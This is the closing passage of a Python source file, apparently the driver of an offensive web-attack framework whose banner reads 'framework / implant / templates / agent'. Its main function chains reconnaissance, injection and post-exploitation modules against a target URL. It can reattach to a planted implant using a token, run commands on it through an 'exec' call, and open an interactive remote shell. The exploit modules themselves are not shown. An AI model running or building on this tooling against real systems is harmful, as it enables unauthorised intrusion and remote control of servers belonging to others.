    return cfg


def banner() -> None:
    art = r"""
 ████████╗ ██████╗ ███╗   ███╗ █████╗ ██╗  ██╗ █████╗ ██╗  ██╗
 ╚══██╔══╝██╔═══██╗████╗ ████║██╔══██╗██║  ██║██╔══██╗██║ ██╔╝
    ██║   ██║   ██║██╔████╔██║███████║███████║███████║█████╔╝
    ██║   ██║   ██║██║╚██╔╝██║██╔══██║██╔══██║██╔══██║██╔═██╗
    ██║   ╚██████╔╝██║ ╚═╝ ██║██║  ██║██║  ██║██║  ██║██║  ██╗
    ╚═╝    ╚═════╝ ╚═╝     ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝"""
    print(col(art, C.MAG, C.B))
    print(col(f"  v{VERSION}  framework / implant / templates / agent", C.D))
    print(col("  by Persephrak Projects\n", C.D))


def main(argv: list[str]) -> int:
    cfg = parse(argv)
    global LOG
    LOG = Log(cfg.quiet)
    banner()
    tpl = TplEngine(cfg)

    if cfg.update:
        tpl.update()
        return 0

    if not cfg.url and not cfg.connect:
        print("need --url or --connect"); return 2

    tpl.load()

    if cfg.connect:
        q = urllib.parse.urlparse(cfg.connect)
        tok = urllib.parse.parse_qs(q.query).get("k", [""])[0]
        gate = Gate(cfg.rate)
        http = Http(cfg, gate)
        st = Store(cfg); ag = Agent(cfg)
        sh = Shell(cfg, http, ag)
        if not sh.attach(f"{q.scheme}://{q.netloc}{q.path}", tok):
            return 1
        if cfg.onexec:
            print(json.dumps(sh.call("exec", c=cfg.onexec), indent=1))
        if cfg.interactive or not cfg.onexec:
            sh.repl()
        ag.save(); return 0

    gate = Gate(cfg.rate)
    http = Http(cfg, gate)
    st = Store(cfg)
    ag = Agent(cfg)
    if ag.tpl_stale() and ag.confirmed():
        ag.reset_bypass()

    venice = Venice(cfg)
    rec = Recon(cfg, http, st, ag)
    aud = Audit(cfg, http, st)
    inj = Inject(cfg, http, st, ag, venice)
    sh = Shell(cfg, http, ag)
    post = PostEx(cfg, http, st, ag, sh)
    rep = Report(cfg, st, http, ag, venice, tpl)

    if ag.shell().get("url"):
        LOG.info(f"known implant: {ag.shell()['url']}")
        sh.attach(ag.shell()["url"], ag.shell().get("token", ""))

    def bye(*_):
        LOG.info("interrupted, writing report")
        try:
            rep.write(); ag.save()
        finally:
            sys.exit(130)
    signal.signal(signal.SIGINT, bye)

    LOG.info(f"target {cfg.url}")
    if cfg.proxies:
        LOG.info(f"proxy {', '.join(cfg.proxies)}")
    if cfg.pause:
        LOG.info("request pause ON")
    LOG.info(f"agent run #{ag.data.get('runs')} ({ag.path})")

    ctx: dict = {}
    chain = build_chain(cfg, rec, aud, inj, post, sh, tpl, http, st, ag)
    try:
        chain.run(ctx, cfg.only, cfg.skip)
    except SystemExit:
        rep.write(); ag.save(); raise
    except Exception as e:
        LOG.err(f"fatal: {e}")
    finally:
        try:
            if sh.url:
                if cfg.onexec:
                    print(json.dumps(sh.call("exec", c=cfg.onexec), indent=1))
                if cfg.interactive:
                    sh.repl()
            rep.write(); ag.save()
        except SystemExit:
            raise
        except Exception as e:
            LOG.err(str(e))

    t = {}
    for f in st.findings:
        t[f["sev"]] = t.get(f["sev"], 0) + 1
    print()
    LOG.ok(f"done: {t or 'no findings'} | {len(http.history)} requests | agent saved")
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))

